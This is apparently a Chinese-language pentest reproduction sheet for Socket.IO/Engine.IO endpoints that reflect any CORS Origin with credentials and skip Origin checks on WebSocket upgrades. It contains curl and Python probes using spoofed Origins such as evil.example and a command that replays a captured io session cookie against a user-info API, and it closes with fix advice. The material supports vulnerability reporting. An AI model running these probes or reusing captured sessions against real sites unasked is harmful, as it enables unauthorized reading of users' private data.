# Socket.IO / Engine.IO 通道 CORS + WebSocket Origin 校验缺失（通用复现单）

## 0. 端点定位
主站/前端 bundle 里 grep：`EIO=4`、`transport=polling`、`io(`、`wss://`、`socket`。
常见路径候选：`/socket.io/`、`/ws/`、`/bet/`、`/<业务前缀>/`。
探活一发（谁回 `0{"sid":...}` 谁就是端点）：
```bash
for p in socket.io bet ws; do
  echo "== $p"
  curl -sk --noproxy '*' -o - -D - "https://<host>/$p/?EIO=4&transport=polling" | head -20
done
```

## 1. polling 握手 —— 任意 Origin 反射 + credentials:true
```bash
curl -sk --noproxy '*' -H 'Origin: https://evil.example' -D - \
  "https://<host>/<path>/?EIO=4&transport=polling&device=h5"
```
观察到的原始回包形态（脱敏）：
```
HTTP/2 200
set-cookie: io=<REDACTED_SID>
access-control-allow-origin: https://evil.example
access-control-allow-credentials: true

<2-byte binary prefix>0{"sid":"<REDACTED_SID>","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":60000}
```
判据：ACAO == 自己发的 Origin（非 `*`）且 ACAC: true。

## 2. Origin 变体矩阵 —— 证明白名单缺失
```bash
for o in "https://evil.example" "null" "http://127.0.0.1" "https://<主域>.evil.example"; do
  printf '%-32s ' "$o"
  curl -sk --noproxy '*' -o /dev/null -D - -H "Origin: $o" \
    "https://<host>/<path>/?EIO=4&transport=polling&device=h5" \
    | grep -i -E 'access-control-allow-(origin|credentials)' | tr -d '\r' | paste -sd' '
done
```
全反射 → 无白名单；只回 `*` → 不构成凭据态跨源读取（另论）；回固定域 → 不是本漏洞。

## 3. WebSocket 升级 —— 零 Origin 校验
```python
import asyncio, websockets

BASE = "wss://<host>/<path>/?EIO=4&transport=websocket&device=h5"

async def probe(origin=None):
    kw = {"proxy": None}                      # 绕开系统代理，形态随 websockets 版本
    if origin is not None:
        kw["additional_headers"] = {"Origin": origin}
    try:
        async with websockets.connect(BASE, **kw) as ws:
            for _ in range(3):
                msg = await ws.recv()
                print(f"[{origin}] <- {str(msg)[:200]}")
    except Exception as e:
        print(f"[{origin}] FAIL {type(e).__name__}: {e}")

for o in ["https://evil.example", "http://127.0.0.1", None]:
    asyncio.run(probe(o))
```
实测输出形态：
```
[<https://evil.example>] <- 0{"sid":"<sid>","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":60000}
[<https://evil.example>] <- 42["newLiveNumChange", ...]
[<http://127.0.0.1>]     <- 0{"sid":"<sid2>",...}
[<None>]                 <- 0{"sid":"<sid3>",...}
```
三种情况无差别 → Origin 完全不参与准入判定。

## 4. 边界判定（决定 severity）
- 只拿到公开广播（live 计数、公共赔率推送） → low。
- 拿到与 `io` 会话绑定的私有事件（余额、订单、消息） → medium/high，需保存原始帧做证据。
- `io` cookie 同时用于 REST 鉴权时，把 sid 拿去打业务接口验证：
```bash
curl -sk --noproxy '*' -b "io=<sid>" "https://<api-host>/<user-info-endpoint>"
```

## 5. 一句话修复视角（供报告用）
polling 侧把 ACAO 改成显式白名单（禁止回显、禁止 `null`、禁止 `*` 配 credentials）；
WebSocket 侧在 upgrade 阶段校验 Origin 属于白名单，不通过直接 403 拒绝握手。